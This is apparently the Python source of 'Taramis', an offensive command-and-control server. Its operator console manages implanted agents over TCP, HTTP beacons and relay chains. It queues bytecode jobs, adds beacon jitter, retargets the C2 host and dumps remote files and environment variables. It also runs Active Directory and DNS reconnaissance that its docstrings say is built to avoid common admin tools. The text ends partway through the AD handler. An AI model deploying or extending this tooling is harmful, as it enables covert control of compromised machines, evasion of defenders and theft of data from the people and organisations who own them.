#!/usr/bin/env python3
"""Taramis management server (interactive CLI).

Design goals
------------
- Multiple agents can connect concurrently.
- Operator can "enter" an agent (like ssh) with `use <id>`.
- Jobs:
    - `runbc <file.bc|file.tlg>` / `bgbc <file.bc|file.tlg>`
- Convenience builtins (compiled to bytecode on the fly, using VM hostcalls):
    - `pwd`, `cd`, `ls`, `upload`, `download`

Wire protocol (TCP, line-oriented)
---------------------------------
Client -> Server:
  HELLO <platform>\n            # sent once after connect
  POLL\n
  OUT <hex_utf8>\n               # stdout/stderr stream (UTF-8, hex-encoded)
  DONE\n                         # marks the currently running job as done

Server -> Client (in response to POLL):
  NOOP\n
  <hex_bytecode>\n               # bytecode module blob hex; whitespace allowed

Notes
-----
- The agent treats any reply other than `NOOP` as bytecode hex.
- Some commands transfer binary via stdout using a sentinel prefix:
    __BINHEX__<hex>\n
  The CLI intercepts those lines and does not print them.
"""

from __future__ import annotations

import cmd
import os
import queue
try:
    import readline  # line editing + history for the console
except ImportError:  # pragma: no cover - Windows without readline builds
    readline = None  # type: ignore
import socket
import subprocess
import shlex
import sys
import tempfile
import threading
import time
from dataclasses import dataclass, field
from datetime import datetime
from difflib import get_close_matches
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Dict, Optional, List, Tuple


REPO_ROOT = Path(__file__).resolve().parents[1]

# ---- terminal helpers ----------------------------------------------------

def _use_colors() -> bool:
    import sys
    return os.environ.get("NO_COLOR") is None and sys.stdout.isatty()


class C:
    """ANSI color codes, disabled automatically when not a color terminal."""
    _on = _use_colors()

    BOLD = "\033[1m" if _on else ""
    DIM = "\033[2m" if _on else ""
    GREEN = "\033[32m" if _on else ""
    CYAN = "\033[36m" if _on else ""
    YELLOW = "\033[33m" if _on else ""
    RED = "\033[31m" if _on else ""
    RESET = "\033[0m" if _on else ""


def _readline(sock: socket.socket) -> Optional[bytes]:
    buf = bytearray()
    while True:
        try:
            chunk = sock.recv(1)
        except OSError:
            return None
        if not chunk:
            return None
        buf += chunk
        if chunk == b"\n":
            return bytes(buf)


def _sendall(sock: socket.socket, data: bytes) -> None:
    view = memoryview(data)
    while view:
        n = sock.send(view)
        view = view[n:]


def _hex(data: bytes) -> str:
    return data.hex()


def _unhex(hex_s: str) -> bytes:
    return bytes.fromhex(hex_s)


def _tlg_compiler():
    """Import the TLG compiler in-process (tools/taramis_lang.py).

    In-process instead of a subprocess: job compilation is a frequent path
    and structured errors (TlgError with line/col) propagate to the caller.
    """
    tools_dir = str(REPO_ROOT / "tools")
    if tools_dir not in sys.path:
        sys.path.insert(0, tools_dir)
    import taramis_lang  # type: ignore
    return taramis_lang


def compile_tlg_source(tlg_path: Path, out_bc: Path) -> None:
    """Compile a .tlg job module to .bc in-process.

    Job modules are compiled with a dedicated procedure-ID namespace
    (--proc-id-base 3000, --helper-base 6000) so they can never collide with the
    procedures of the host program (the agent) that imports them. The agent
    unloads this range with PROC_CLEAR after each job.

    Raises RuntimeError whose message already contains the source location
    (e.g. "line 3, col 5: ...") so consoles can print it verbatim.
    """
    tlg = _tlg_compiler()
    try:
        tlg.compile_file(
            str(tlg_path.resolve()), str(out_bc),
            proc_id_base=3000, helper_base=6000,
        )
    except tlg.TlgError as e:
        raise RuntimeError(f"tlg compilation failed: {e}") from None


def _compile_tlg_to_bc(tlg_path: Path) -> bytes:
    """Compile a .tlg job module to .bc, return the bytecode bytes."""
    with tempfile.TemporaryDirectory() as td:
        out_bc = Path(td) / (tlg_path.stem + ".bc")
        compile_tlg_source(tlg_path, out_bc)
        return out_bc.read_bytes()


def _render_template(template_path: Path, **repl: str) -> str:
    s = template_path.read_text(encoding="utf-8")
    for k, v in repl.items():
        s = s.replace(k, v)
    return s


def _compile_template(template_path: Path, **repl: str) -> bytes:
    rendered = _render_template(template_path, **repl)
    with tempfile.TemporaryDirectory() as td:
        tmp = Path(td) / "tmp.tlg"
        tmp.write_text(rendered, encoding="utf-8")
        return _compile_tlg_to_bc(tmp)


def _complete_path(text: str, exts: Optional[Tuple[str, ...]] = None) -> List[str]:
    """Simple local filesystem completion."""
    if not text:
        text = "./"
    p = Path(text)
    base = p.parent if p.parent != Path(".") else Path(".")
    prefix = p.name
    out: List[str] = []
    try:
        for child in base.iterdir():
            name = str(child)
            if not child.name.startswith(prefix):
                continue
            if child.is_dir():
                out.append(name + os.sep)
            else:
                if exts is None or child.suffix.lower() in exts:
                    out.append(name)
    except OSError:
        return []
    return sorted(out)


@dataclass
class Job:
    jid: int
    desc: str
    bc_hex: str
    args: List[str] = field(default_factory=list)
    state: str = "queued"  # queued|running|done


@dataclass
class Agent:
    aid: int
    sock: Optional[socket.socket]      # None for HTTP-beacon agents
    addr: Tuple[str, int]
    platform: str = "unknown"  # "linux"|"windows"|"unknown"
    bid: str = ""              # stable beacon identity ("ID" line)
    transport: str = "tcp"     # "tcp"|"http"
    last_seen: float = 0.0     # monotonic timestamp of the last beacon/poll
    dead_tcp: bool = False     # TCP socket gone, waiting for a reattach
    jobs: List[Job] = field(default_factory=list)
    out_q: "queue.Queue[str]" = field(default_factory=queue.Queue)
    bin_q: "queue.Queue[str]" = field(default_factory=queue.Queue)  # __BINHEX__ payloads
    lock: threading.Lock = field(default_factory=threading.Lock)
    next_jid: int = 1
    link_parent: Optional[int] = None   # aid of the relaying agent (transport "link")
    link_tag: str = ""                  # "L <tag> " routing tag inside the relay

    def enqueue_bc(self, bc_blob: bytes, desc: str, args: Optional[List[str]] = None) -> int:
        with self.lock:
            jid = self.next_jid
            self.next_jid += 1
            j = Job(jid=jid, desc=desc, bc_hex=_hex(bc_blob) + "\n", args=args or [])
            self.jobs.append(j)
            return jid

    def _pop_next_queued(self) -> Optional[Job]:
        with self.lock:
            for j in self.jobs:
                if j.state == "queued":
                    j.state = "running"
                    return j
        return None

    def mark_done(self) -> None:
        with self.lock:
            for j in self.jobs:
                if j.state == "running":
                    j.state = "done"
                    return

    def is_done(self, jid: int) -> bool:
        with self.lock:
            return any(j.jid == jid and j.state == "done" for j in self.jobs)


class ServerState:
    def __init__(self) -> None:
        self.agents: Dict[int, Agent] = {}
        self._aid = 1
        self.lock = threading.Lock()

    def add_agent(self, sock: Optional[socket.socket], addr: Tuple[str, int]) -> Agent:
        with self.lock:
            aid = self._aid
            self._aid += 1
            a = Agent(aid=aid, sock=sock, addr=addr)
            self.agents[aid] = a
            return a

    def beacon_agent(self, bid: str, addr: Tuple[str, int],
                     transport: str = "http") -> Optional[Agent]:
        """Return the persistent agent object for a beacon identity.

        Reattaches to a previous session with the same beacon id (a TCP
        agent switching to HTTP/HTTPS keeps its session id, queued jobs, ...).
        """
        with self.lock:
            for a in self.agents.values():
                if a.bid == bid:
                    a.transport = transport
                    a.sock = None
                    a.dead_tcp = False
                    a.addr = addr
                    return a
            a = Agent(aid=self._aid, sock=None, addr=addr,
                      bid=bid, transport=transport)
            self.agents[self._aid] = a
            self._aid += 1
            return a

    def link_child(self, parent: Agent, tag: str) -> Optional[Agent]:
        """Return the session of a chained agent behind a relay.

        Chained agents speak the normal protocol through their relay: every
        child line arrives prefixed with "L <tag> " and replies are sent
        back with the same prefix (the relay routes them to the child).
        """
        with self.lock:
            for a in self.agents.values():
                if a.link_parent == parent.aid and a.link_tag == tag:
                    a.last_seen = time.monotonic()
                    return a
            a = Agent(aid=self._aid, sock=None, addr=parent.addr,
                      transport="link", link_parent=parent.aid, link_tag=tag)
            self.agents[self._aid] = a
            self._aid += 1
            return a

    def remove_agent(self, aid: int) -> None:
        """Drop an agent; chained agents of a dropped relay go with it."""
        with self.lock:
            self.agents.pop(aid, None)
            for k in [k_ for k_, a_ in self.agents.items()
                      if a_.link_parent == aid]:
                del self.agents[k]

    def rebind_by_bid(self, shell: Agent, bid: str) -> None:
        """A TCP connection just announced beacon id `bid`.

        If a previous session with the same id is waiting to reattach (dead
        TCP socket, or migrated to HTTP beacons), merge it into `shell`: the
        session keeps its aid, job list and output queues, so the console
        follows the SAME agent across transport switches and reconnects.
        """
        if not bid:
            return
        with self.lock:
            ghost = None
            for a in self.agents.values():
                if a is not shell and a.bid == bid and (
                        a.transport in ("http", "https") or a.dead_tcp):
                    ghost = a
                    break
            if ghost is None:
                return
            shell.aid = ghost.aid
            shell.jobs = ghost.jobs
            shell.out_q = ghost.out_q
            shell.bin_q = ghost.bin_q
            shell.next_jid = ghost.next_jid
            # drop both registrations, re-register shell under the kept aid
            for aid in [k for k, v in self.agents.items() if v is shell or v is ghost]:
                del self.agents[aid]
            self.agents[shell.aid] = shell

    def get(self, aid: int) -> Optional[Agent]:
        with self.lock:
            return self.agents.get(aid)

    def list_agents(self) -> List[Agent]:
        with self.lock:
            return list(self.agents.values())


def process_agent_line(st: "ServerState", agent: Agent, line: str,
                      sock: Optional[socket.socket],
                      resp: Optional[List[str]] = None,
                      _prefix: str = "") -> None:
    """Handle one agent->server protocol line.

    Replies (NOOP / JOB + bytecode) are written to `sock` when it is given
    (persistent TCP transport), otherwise appended to `resp` (HTTP beacon).
    Replies to a chained agent are prefixed with `_prefix` ("L <tag> "):
    the relaying agent routes them to the right child.
    """
    def emit(data: str) -> None:
        if sock is not None:
            _sendall(sock, (_prefix + data).encode("utf-8"))
        elif resp is not None:
            resp.append(_prefix + data)

    agent.last_seen = time.monotonic()

    if line.startswith("L "):
        # chained-agent line tunneled through a relay: "L <tag> <inner line>"
        rest = line[2:]
        sp = rest.find(" ")
        if sp > 0 and rest.endswith("\n"):
            tag = rest[:sp]
            if len(tag) <= 80:
                child = st.link_child(agent, tag)
                if child is not None:
                    process_agent_line(st, child, rest[sp + 1:],
                                       sock, resp, _prefix=f"L {tag} ")
        return

    if line.startswith("HELLO "):
        agent.platform = line[6:].strip() or "unknown"
        return

    if line.startswith("ID "):
        bid = line[3:].strip()
        st.rebind_by_bid(agent, bid)
        agent.bid = bid
        return

    if line == "POLL\n":
        j = agent._pop_next_queued()
        if j is None:
            emit("NOOP\n")
        else:
            if j.args:
                # JOB header: args are UTF-8 hex-encoded tokens.
                parts = ["JOB"] + [_hex(a.encode("utf-8")) for a in j.args]
                emit(" ".join(parts) + "\n")
            emit(j.bc_hex)
        return

    if line.startswith("OUT "):
        hex_payload = line[4:].strip()
        try:
            msg = _unhex(hex_payload).decode("utf-8", errors="replace")
        except Exception:
            msg = "[bad OUT payload]"

        # Binary framing (download)
        if msg.startswith("__BINHEX__"):
            agent.bin_q.put(msg[len("__BINHEX__") :].strip())
        else:
            agent.out_q.put(msg)
        return

    if line == "DONE\n":
        agent.mark_done()
        return

    # unknown lines: ignore


class AgentThread(threading.Thread):
    def __init__(self, st: ServerState, agent: Agent):
        super().__init__(daemon=True)
        self.st = st
        self.agent = agent

    def run(self) -> None:
        sock = self.agent.sock
        assert sock is not None
        while True:
            line_b = _readline(sock)
            if line_b is None:
                break
            line = line_b.decode("utf-8", errors="replace")
            process_agent_line(self.st, self.agent, line, sock)

        try:
            sock.close()
        except OSError:
            pass
        # Sessions with a beacon identity survive a TCP drop: the agent may
        # be switching transport (the console keeps its session this way).
        if self.agent.bid:
            self.agent.dead_tcp = True
        else:
            self.st.remove_agent(self.agent.aid)


def _resolve_module(name: str) -> Optional[Path]:
    """Resolve a module reference for runbc/bgbc.

    Order:
    1. literal path as given (.bc/.tlg)
    2. local file with an implied extension (sysinfo -> ./sysinfo.bc)
    3. wrappers/ by stem (sysinfo -> wrappers/sysinfo.bc or .tlg)
    4. the control-socket push dir (files uploaded by remote clients)
    """
    p = Path(name)
    if p.exists():
        return p
    for ext in (".bc", ".tlg", ".mbc1"):  # .mbc1 = legacy alias
        cand = Path(name + ext)
        if cand.exists():
            return cand
    wdir = REPO_ROOT / "wrappers"
    for ext in (".bc", ".tlg", ".mbc1"):  # .mbc1 = legacy alias
        cand = wdir / (p.stem + ext)
        if cand.exists():
            return cand
    if _PUSH_DIR is not None:
        for cand_name in (name, p.stem + ".bc", p.stem + ".tlg"):
            cand = _PUSH_DIR / Path(cand_name).name
            if cand.exists():
                return cand
    return None


def _complete_module(text: str) -> List[str]:
    """Complete module references: wrapper stems plus local module files."""
    out: List[str] = []
    has_sep = "/" in text or "\\" in text
    if text and not has_sep:
        wdir = REPO_ROOT / "wrappers"
        if wdir.is_dir():
            for f in sorted(wdir.glob(text + "*")):
                if f.suffix in (".bc", ".tlg", ".mbc1"):  # .mbc1 = legacy alias
                    out.append(f.stem)
    if not text or has_sep:
        out.extend(_complete_path(text, exts=(".bc", ".tlg", ".mbc1")))
    return sorted(set(out))


class TaramisCLI(cmd.Cmd):
    """The operator console.

    Conveniences:
    - readline line editing + persistent history (~/.taramis_history)
    - bare module names resolve against wrappers/ (runbc sysinfo)
    - `last` re-runs the previous dispatching command (empty line is a no-op)
    - unknown commands get a "did you mean" hint
    """

    intro = ("Taramis operator console - type 'help' (or '?') for commands;\n"
             "TAB completes, history persists, 'last' re-runs the last command.")

    HISTORY_FILE = Path.home() / ".taramis_history"
    # Commands that never count as "last dispatch" nor repeat on empty line.
    # Pure navigation/status commands never become the "last" dispatch.
    _NAV = {"exit", "quit", "eof", "last", "use", "back", "agents", "jobs",
            "fg", "?", "help", ""}

    def __init__(self, st: ServerState, interactive: bool = True,
                 writer: Optional["_ConnWriter"] = None):
        super().__init__()
        self.st = st
        self.interactive = interactive
        # Output routing for remote (control-socket) consoles:
        # when set, _THREAD_OUT installs this writer for our tail thread so
        # streamed agent output goes to the right client connection.
        self._writer = writer
        self.cur_agent: Optional[int] = None
        self._last_cmd: Optional[str] = None
        self._tail_stop = threading.Event()
        self._tail_thread = threading.Thread(target=self._tail_loop, daemon=True)
        self._tail_thread.start()
        if self.interactive:
            self._load_history()

    def _stop_tail(self) -> None:
        self._tail_stop.set()
        if self._tail_thread.is_alive() and self._tail_thread is not threading.current_thread():
            self._tail_thread.join(timeout=1.0)

    # ---- terminal / readline plumbing --------------------------------

    def _load_history(self) -> None:
        if readline is None:
            return
        try:
            readline.read_history_file(str(self.HISTORY_FILE))
        except OSError:
            pass

    def _save_history(self) -> None:
        if readline is None or not self.interactive:
            return
        try:
            readline.set_history_length(1000)
            readline.write_history_file(str(self.HISTORY_FILE))
        except OSError:
            pass

    @property
    def prompt(self) -> str:
        if self.cur_agent is None:
            return f"{C.CYAN}taramis{C.RESET}> "
        a = self.st.get(self.cur_agent)
        plat = a.platform if a else "?"
        return (f"{C.CYAN}taramis{C.RESET}"
                f"({C.GREEN}{self.cur_agent}·{plat}{C.RESET})> ")

    def precmd(self, line: str) -> str:
        cmdname = line.strip().split()[0].lower() if line.strip() else ""
        if cmdname not in self._NAV:
            self._last_cmd = line.strip()
        return line

    def emptyline(self) -> bool:
        """An empty line does nothing (`last` re-runs the previous command)."""
        return False

    def default(self, line: str) -> None:
        first = line.strip().split()[0] if line.strip() else ""
        candidates = [n[3:] for n in dir(self) if n.startswith("do_")]
        hits = get_close_matches(first, candidates, n=2, cutoff=0.6)
        hint = f" (did you mean: {' / '.join(hits)}?)" if hits else ""
        print(f"{C.RED}unknown command: {first}{C.RESET}{hint}")
        print("type 'help' or '?' for the command list")

    def _tail_loop(self) -> None:
        # Prints agent outputs opportunistically without blocking the CLI.
        if self._writer is not None:
            _THREAD_OUT.install(self._writer)
        while not self._tail_stop.is_set():
            time.sleep(0.05)
            a = self.st.get(self.cur_agent) if self.cur_agent else None
            if not a:
                continue
            try:
                msg = a.out_q.get_nowait()
            except queue.Empty:
                continue
            print(msg, end="")

    # ---- top-level navigation -----------------------------------------

    def _agents_table(self) -> None:
        agents = self.st.list_agents()
        if not agents:
            print(f"{C.DIM}(no agents connected){C.RESET}")
            return
        for a in agents:
            mark = f"{C.GREEN}*{C.RESET}" if a.aid == self.cur_agent else " "
            extra = ""
            if a.transport in ("http", "https"):
                idle = time.monotonic() - a.last_seen if a.last_seen else -1
                idle_s = f"{idle:.0f}s" if idle >= 0 else "-"
                extra = f"  transport={a.transport} (seen {idle_s} ago)"
            elif a.transport == "link":
                parent = self.st.get(a.link_parent) if a.link_parent else None
                via = parent.aid if parent else "?"
                extra = f"  transport=link (via relay {via})"
            elif a.dead_tcp:
                extra = f"  {C.DIM}transport=tcp (closed, may reattach){C.RESET}"
            print(f"{mark} {C.BOLD}{a.aid}{C.RESET}  {a.addr[0]}:{a.addr[1]}"
                  f"  platform={a.platform}{extra}  jobs={len(a.jobs)}")

    def do_agents(self, arg: str) -> None:
        """agents

List connected agents (the current session is marked with *)."""
        self._agents_table()

    def do_use(self, arg: str) -> None:
        """use [agent_id]

Enter an agent session. Without an id, selects the first connected agent."""
        arg = arg.strip()
        if not arg:
            agents = self.st.list_agents()
            if not agents:
                print("no agent connected yet")
                return
            aid = agents[0].aid
        else:
            try:
                aid = int(arg)
            except ValueError:
                print("usage: use [agent_id]")
                return
        if not self.st.get(aid):
            print("unknown agent; run 'agents' to list ids")
            return
        self.cur_agent = aid

    def do_back(self, arg: str) -> None:
        """back

Leave current agent session."""
        self.cur_agent = None

    def do_exit(self, arg: str) -> bool:
        """exit

Quit the server CLI."""
        self._save_history()
        return True

    do_quit = do_exit

    def do_EOF(self, arg: str) -> bool:
        """EOF (Ctrl-D)

Exit the CLI cleanly instead of looping on end of input."""
        print()
        return self.do_exit(arg)

    def complete_use(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        ids = [str(a.aid) for a in self.st.list_agents()]
        return [i for i in ids if i.startswith(text)]

    # ---- agent session helpers -----------------------------------------

    def _require_agent(self) -> Optional[Agent]:
        if self.cur_agent is None:
            print("not in an agent session; use: use <id>  (or 'use' alone)")
            return None
        a = self.st.get(self.cur_agent)
        if not a:
            print("agent disconnected")
            self.cur_agent = None
            return None
        return a

    def _run_and_wait(self, a: Agent, bc: bytes, desc: str, timeout_s: float = 60.0) -> int:
        jid = a.enqueue_bc(bc, desc)
        print(f"queued job [{jid}]")
        t0 = time.time()
        while True:
            if a.is_done(jid):
                return jid
            if time.time() - t0 > timeout_s:
                print("(timeout waiting for job)")
                return jid
            time.sleep(0.05)

    # ---- jobs -----------------------------------------------------------

    def do_jobs(self, arg: str) -> None:
        """jobs

List jobs for the current agent."""
        a = self._require_agent()
        if not a:
            return
        with a.lock:
            if not a.jobs:
                print("(no jobs)")
                return
            for j in a.jobs:
                color = {"done": C.GREEN, "running": C.YELLOW}.get(j.state, C.DIM)
                print(f"[{j.jid}] {color}{j.state:7s}{C.RESET}  {j.desc}")

    def do_fg(self, arg: str) -> None:
        """fg <job_id>

Stream agent output until the specified job is done."""
        a = self._require_agent()
        if not a:
            return
        try:
            jid = int(arg.strip())
        except ValueError:
            print("usage: fg <job_id>")
            return
        t0 = time.time()
        while True:
            try:
                msg = a.out_q.get(timeout=0.1)
                print(msg, end="")
            except queue.Empty:
                pass
            if a.is_done(jid):
                took = time.time() - t0
                print(f"{C.DIM}[job {jid} done in {took:.1f}s]{C.RESET}")
                return
            cur = self.st.get(a.aid)
            if cur is None or (cur.dead_tcp and cur.transport == "tcp"):
                # agent dropped mid-follow: stop instead of hanging forever
                # (the session is kept: an agent that just switched transport
                # reattaches with its beacon id and can be followed again)
                print(f"{C.RED}[agent disconnected while following job {jid}]{C.RESET}")
                return
            if time.time() - t0 > 120.0:
                print(f"{C.RED}[job {jid} still running after 120s; giving up on fg]"
                      f"{C.RESET} (keep polling with: fg {jid})")
                return

    # ---- bytecode execution ----------------------------------------------

    def _send_module(self, foreground: bool, arg: str) -> None:
        a = self._require_agent()
        if not a:
            return
        parts = shlex.split(arg)
        if not parts:
            print("usage: runbc <module> [args...]")
            print("  <module> is a .bc/.tlg file or a wrappers/ name")
            return
        name = parts[0]
        argv = parts[1:]
        resolved = _resolve_module(name)
        if resolved is None:
            print(f"{C.RED}module not found: {name}{C.RESET}")
            wrappers = sorted(p.stem for p in (REPO_ROOT / "wrappers").glob("*.bc"))
            if wrappers:
                print(f"{C.DIM}available wrappers: {' '.join(wrappers)}{C.RESET}")
            return
        path = resolved
        try:
            if path.suffix.lower() in (".tlg", ".mbc1"):  # .mbc1 = legacy alias
                blob = _compile_tlg_to_bc(path)
            else:
                blob = path.read_bytes()
        except Exception as e:
            print(f"{C.RED}{e}{C.RESET}")
            return
        desc = f"{name} {' '.join(argv)}".strip()
        jid = a.enqueue_bc(blob, desc, args=argv)
        if foreground:
            print(f"{C.DIM}[-> agent] job [{jid}] {desc}{C.RESET}")
            self.do_fg(str(jid))
        else:
            print(f"[queued] job [{jid}] {desc} (follow with: fg {jid})")

    def do_runbc(self, arg: str) -> None:
        """runbc <module> [args...]

Send a bytecode module to the agent and follow its output.
<module> is a .bc/.tlg file path or a bare wrappers/ name
(e.g. 'runbc sysinfo' or 'runbc fs_list /etc')."""
        self._send_module(foreground=True, arg=arg)

    def do_bgbc(self, arg: str) -> None:
        """bgbc <module> [args...]

Same as runbc, but queues the job in the background (fg <id> to follow)."""
        self._send_module(foreground=False, arg=arg)

    def do_sleep(self, arg: str) -> None:
        """sleep <seconds>

Pause for <seconds> (useful in -c scripted sessions)."""
        try:
            dur = float(arg.strip())
        except ValueError:
            dur = 1.0
        time.sleep(max(0.0, min(60.0, dur)))

    def do_last(self, arg: str) -> None:
        """last

Re-run the previous dispatching command (runbc, builtins, ...) verbatim."""
        if not self._last_cmd:
            print("nothing to re-run yet")
            return
        print(f"{C.DIM}[re-run] {self._last_cmd}{C.RESET}")
        self.onecmd(self._last_cmd)

    def complete_runbc(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        return _complete_module(text)

    complete_bgbc = complete_runbc

    # ---- builtins (compiled templates) -------------------------------------

    def _tpl(self, a: Agent, name: str) -> Path:
        plat = a.platform if a.platform in ("linux", "windows") else "linux"
        return REPO_ROOT / "agents" / "builtins" / plat / f"{name}.tlg"

    def do_pwd(self, arg: str) -> None:
        """pwd

Print current working directory (agent-side)."""
        a = self._require_agent()
        if not a:
            return
        bc = _compile_template(self._tpl(a, "pwd"))
        jid = a.enqueue_bc(bc, "pwd")
        print(f"{C.DIM}[job {jid}] pwd{C.RESET}")
        self.do_fg(str(jid))

    def do_c2(self, arg: str) -> None:
        """c2 [show|set host <h>|set port <p>|set transport <tcp|http> [port]|set poll <ms>|set jitter <ms>]

Show or reconfigure the agent's live C2 profile (config store category
"C2"). Changes apply on the next poll/beacon cycle; changing the transport,
host or port causes an immediate reconnect/beacon to the new endpoint.

- `c2` or `c2 show`            print the live profile (agent-side)
- `c2 set host 10.0.0.5`       point the agent at another C2 host
- `c2 set port 9090`           ... another port
- `c2 set transport http 9080` switch to HTTP beacons (optionally port too)
- `c2 set transport tcp`       back to the persistent TCP protocol
- `c2 set poll 1000`           base beacon interval, ms
- `c2 set jitter 250` (or `c2 jitter 250`) random extra delay, ms"""
        a = self._require_agent()
        if not a:
            return
        parts = shlex.split(arg)
        cmd = parts[0] if parts else "show"

        if cmd == "show":
            bc = _compile_template(self._tpl(a, "c2get"))
            jid = a.enqueue_bc(bc, "c2 show")
            print(f"{C.DIM}[job {jid}] c2 show{C.RESET}")
            self.do_fg(str(jid))
            return

        if cmd == "jitter":
            parts = ["set", "jitter"] + parts[1:]
            cmd = "set"

        if cmd != "set" or len(parts) < 3:
            print("usage: c2 [show]")
            print("       c2 set host <host>")
            print("       c2 set port <port>")
            print("       c2 set transport <tcp|http> [port]")
            print("       c2 set poll <ms>")
            print("       c2 set jitter <ms>")
            return
        if parts[1] not in ("host", "port", "transport", "poll", "jitter"):
            print(f"{C.RED}unknown key: {parts[1]}{C.RESET} "
                  f"(host|port|transport|poll|jitter)")
            return

        if parts[1] == "transport":
            mode = parts[2].lower()
            if mode not in ("tcp", "http", "https"):
                print(f"{C.RED}transport must be tcp, http or https{C.RESET}")
                return
            if len(parts) >= 4 and parts[3].isdigit():
                # New endpoint + transport switched atomically in ONE job:
                # two separate jobs would leave the agent speaking TCP to
                # the HTTP listener (or the reverse) between the two
                # updates, and it would hang on that connection.
                self._send_module(True, f"c2set BOTH {parts[3]} {mode}")
            else:
                print(f"{C.RED}switching transport needs the new beacon port{C.RESET}")
                print("       e.g. c2 set transport http 9080")
                print("       (the TCP console port and the HTTP beacon port differ,)")
                print("        so the agent must switch endpoint and transport at once)")
            return

        key = {"host": "HOST", "port": "PORT", "poll": "POLL",
               "jitter": "JITR"}[parts[1]]
        if key in ("POLL", "JITR") and not parts[2].isdigit():
            print(f"{C.RED}{parts[1]} expects a number of milliseconds{C.RESET}")
            return
        self._send_module(True, f"c2set {key} {parts[2]}")

    # ---- convenience builtins backed by wrappers/ -------------------------

    def _shortcut(self, modname: str, extra_args: str = "") -> None:
        """Run wrappers/<modname> foreground as if it were a console builtin."""
        arg = modname + (" " + extra_args if extra_args else "")
        arg = arg.strip()
        self._send_module(True, arg)

    def do_ps(self, arg: str) -> None:
        """ps [aux|ef|...]

List running processes (wrappers/ps, forwarded arguments go to `ps`)."""
        self._shortcut("ps", arg)

    def do_whoami(self, arg: str) -> None:
        """whoami

Print the current user (wrappers/whoami)."""
        self._shortcut("whoami")

    def do_env(self, arg: str) -> None:
        """env

Dump the agent's environment variables (wrappers/env)."""
        self._shortcut("env")

    def do_hostname(self, arg: str) -> None:
        """hostname

Print the machine name (wrappers/hostname)."""
        self._shortcut("hostname")

    # ---- file / introspection builtins (templates in agents/builtins/) ---

    def do_cat(self, arg: str) -> None:
        """cat <remote_path>

Print a whole file from the agent (full dump, no size cap)."""
        a = self._require_agent()
        if not a:
            return
        path = arg.strip().strip('"')
        if not path:
            print("usage: cat <remote_path>")
            return
        bc = _compile_template(self._tpl(a, "cat"), __PATH__=path)
        jid = a.enqueue_bc(bc, f"cat {path}")
        print(f"{C.DIM}[job {jid}] cat {path}{C.RESET}")
        self.do_fg(str(jid))

    def do_id(self, arg: str) -> None:
        """id

Print the agent's user identity (uid/gid + names on Linux,
GetUserNameW on Windows) - zero fork."""
        a = self._require_agent()
        if not a:
            return
        bc = _compile_template(self._tpl(a, "id"))
        jid = a.enqueue_bc(bc, "id")
        print(f"{C.DIM}[job {jid}] id{C.RESET}")
        self.do_fg(str(jid))

    def do_uptime(self, arg: str) -> None:
        """uptime

Print uptime and load average (Linux: /proc, Windows: GetTickCount64)."""
        a = self._require_agent()
        if not a:
            return
        bc = _compile_template(self._tpl(a, "uptime"))
        jid = a.enqueue_bc(bc, "uptime")
        print(f"{C.DIM}[job {jid}] uptime{C.RESET}")
        self.do_fg(str(jid))

    def do_netstat(self, arg: str) -> None:
        """netstat

List TCP sockets (listening + connected) with state.
Linux: /proc/net/tcp{,6}, Windows: GetExtendedTcpTable."""
        a = self._require_agent()
        if not a:
            return
        bc = _compile_template(self._tpl(a, "netstat"))
        jid = a.enqueue_bc(bc, "netstat")
        print(f"{C.DIM}[job {jid}] netstat{C.RESET}")
        self.do_fg(str(jid))

    def do_grep(self, arg: str) -> None:
        """grep <pattern> <remote_path>

Print the lines of a remote file matching a POSIX regex. Zero fork
(the agent's RE_MATCH hostcall does the matching)."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if len(parts) != 2:
            print("usage: grep <pattern> <remote_path>")
            return
        pattern, path = parts
        bc = _compile_template(self._tpl(a, "grep"),
                               __PATTERN__=pattern, __PATH__=path)
        jid = a.enqueue_bc(bc, f"grep {pattern} {path}")
        print(f"{C.DIM}[job {jid}] grep {pattern} {path}{C.RESET}")
        self.do_fg(str(jid))

    # ---- network / directory recon builtins (templates in builtins/) ---

    def complete_dns(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        return [t for t in ("a", "srv") if t.startswith(text)]

    def do_dns(self, arg: str) -> None:
        """dns <name> [a|srv] [server]

Resolve a name from the agent WITHOUT nslookup/dig/getent/Resolve-DnsName:
a raw UDP DNS query (A or SRV) via FFI on the agent's own socket. The
nameserver comes from the OS configuration unless [server] is given.
SRV records are the AD recon primitive (_ldap._tcp.dc._msdcs.<domain>)."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        if not parts:
            print("usage: dns <name> [a|srv] [server]")
            return
        name = parts[0]
        rtype = "a"
        server = ""
        if len(parts) > 1:
            if parts[1] in ("a", "srv"):
                rtype = parts[1]
                if len(parts) > 2:
                    server = parts[2]
            else:
                server = parts[1]
        bc = _compile_template(self._tpl(a, "dns"),
                               __NAME__=name, __TYPE__=rtype, __SERVER__=server)
        label = f"dns {name} {rtype}".strip() + (f" {server}" if server else "")
        jid = a.enqueue_bc(bc, label)
        print(f"{C.DIM}[job {jid}] {label}{C.RESET}")
        self.do_fg(str(jid))

    def complete_ad(self, text: str, line: str, begidx: int, endidx: int) -> List[str]:
        return [t for t in ("dc", "users", "groups", "localgroups",
                            "shares", "sessions", "user")
                if t.startswith(text)]

    def do_ad(self, arg: str) -> None:
        """ad [dc|users|groups|localgroups|shares|sessions|user] [arg]

Active Directory recon from the agent, WITHOUT net.exe/nltest/wmic/
PowerShell - raw NetApi32 / directory-configuration reads only:
  dc                       locate the domain controller (DsGetDcName)
  users [dc|server]        account names (domain SAM via a DC, else local)
  groups [dc|server]       domain global groups
  localgroups [server]     local groups of the host
  shares [server]          shared resources
  sessions [server]        WHO is connected right now (prime telemetry)
  user <name>              one account's details
On Linux the command reports the host's own domain-join configuration
(kerberos realm, KDCs, sssd domains, samba workgroup) from plain files."""
        a = self._require_agent()
        if not a:
            return
        try:
            parts = shlex.split(arg)
        except ValueError as e:
            print(f"parse error: {e}")
            return
        what = parts[0] if parts else "dc"
        who = parts[1] if len(parts) > 1 else ""
        bc = _compile_template(self._tpl(a, "ad"), __WHAT__=what, __ARG__=who)
        label = f"ad {what}".strip() + (f" {who}" if who else "")
        jid = a.enqueue_bc(bc, label)
